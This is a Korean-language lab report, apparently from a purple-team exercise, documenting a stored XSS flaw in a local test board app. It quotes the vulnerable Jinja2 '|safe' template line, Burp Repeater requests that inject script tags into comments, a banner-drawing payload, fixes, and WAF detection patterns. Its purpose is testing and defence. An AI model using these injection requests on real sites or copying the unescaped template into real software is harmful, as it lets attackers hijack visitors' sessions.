# Phase 2 증적 — OpenBoard Stored XSS (수동 점검)

> **대상**: OpenBoard `http://localhost:8081` · `/post/1` 댓글 기능
> **분류**: Stored XSS (Critical) · **자동 스캔(ARTEX·ASM) 제외 항목** — 쓰기 요청이 필요해 비파괴 자동 스캔이 건너뜀 → 수동 점검에서만 확인
> **점검일**: 2026-12-11 · 격리 로컬 랩 · 무해 페이로드만 사용

---

## 1. 근본 원인 (소스 레벨)

`lab/targets/02-openboard/templates/post.html:35`
```jinja
<div class="ctext">{{ c['body']|safe }}</div>
```
- Jinja2의 `|safe` 필터가 **HTML 이스케이프를 비활성화** → 댓글 `body`에 넣은 `<script>`가 그대로 렌더/실행됨.
- 저장 경로: `app.py:88` `POST /post/<pid>/comment` → `INSERT INTO comments(...body...)` (필터링 없음) → `GET /post/<pid>` 재조회 시 모든 방문자 브라우저에서 실행 = **Stored(지속형)**.

## 2. 재현 — Burp Repeater 동등 요청/응답

### ① 주입 요청 (악성 댓글 등록)
```http
POST /post/1/comment HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded

author=pentester&body=<script>alert('XSS-burp-demo')</script>
```
**응답**
```http
HTTP/1.1 302 FOUND
Location: /post/1
Server: Werkzeug/3.1.9 Python/3.12.16
```

### ② 저장 확인 (재조회)
```http
GET /post/1 HTTP/1.1
Host: 127.0.0.1:8081
```
**응답 본문 (발췌)** — 페이로드가 **이스케이프 없이 RAW로** 포함됨:
```html
<div class="ctext"><script>alert('XSS-burp-demo')</script></div>
```
> 판정: `&lt;script&gt;`(이스케이프) 아님 → 브라우저가 `<script>`를 **실행** → Stored XSS 취약 확인.

## 3. 브라우저 실행 증적

시각적 증명을 위해 non-blocking 페이로드를 주입해 상단 배너를 띄움:
```html
<script>document.body.insertAdjacentHTML("afterbegin",
  "<div style='...red banner...'>⚠ Stored XSS FIRED — injected via /post/1/comment (body rendered with |safe)</div>")</script>
```

![Stored XSS 실행 화면](images/phase2-05-stored-xss-fired.png)

→ 상단 빨간 배너 = 댓글 `body`에 저장된 스크립트가 **페이지 로드 시 실제 실행**됨. `security-check` 댓글은 본문이 텍스트가 아니라 코드로 실행되어 비어 보임.

## 3-B. Burp Suite GUI 시연 (Repeater)

실제 Burp Suite(Community v2026.11.3)로도 동일하게 재현:
1. 프록시 리스너를 `127.0.0.1:8888`로 설정(기본 8080은 ACME 타깃과 충돌) · Scope는 로컬 3종만
2. 프록시 경유 요청을 **HTTP history → Send to Repeater**
3. Repeater에서 `body`를 `<script>alert('XSS-burp-repeater')</script>`로 수정 후 **Send** → 302
4. **Follow redirection**으로 `GET /post/1` 응답 확인 → 주입 스크립트가 RAW로 저장됨

**① 주입 요청/응답 (Repeater)**
![Burp Repeater 주입](images/phase2-06-burp-repeater-inject.png)

**② 저장 증명 (GET /post/1 응답에 RAW `<script>` 하이라이트)**
![Burp Repeater 증명](images/phase2-07-burp-repeater-stored-proof.png)

> 응답 소스에 `<!-- [V2] Stored XSS: ... -->` 주석과 함께 `<div class="ctext"><script>alert('XSS-burp-repeater')</script></div>` 가 이스케이프 없이 그대로 포함 → 브라우저에서 실행.

## 4. 영향 / 대응

| 항목 | 내용 |
|---|---|
| 영향 | 세션 탈취, 피싱 삽입, 관리자 UI 자동조작 등 — 해당 글을 보는 모든 사용자에게 실행 |
| 대응 | `|safe` 제거(기본 자동이스케이프 사용), 또는 서버측 입력 정화(bleach 등), CSP 헤더(`script-src`) 추가 |
| 탐지 포인트(Phase 3) | 댓글 `body`에 `<script` / `onerror=` / `javascript:` 등 패턴 — WAF·로그 룰로 탐지 |

## 5. 자동 vs 수동

| | ARTEX(자동) | ASM(자동) | Burp/수동 |
|---|---|---|---|
| Stored XSS | ✖ (쓰기 필요) | ✖ (비파괴 제외, INFO 노트만) | ✅ 확인 |

> **포인트**: 비파괴 자동 스캔이 원칙상 건너뛴 취약점을 **사람이 요청을 조작해 증명** — 퍼플팀에서 수동 점검의 가치를 보여주는 대표 사례.
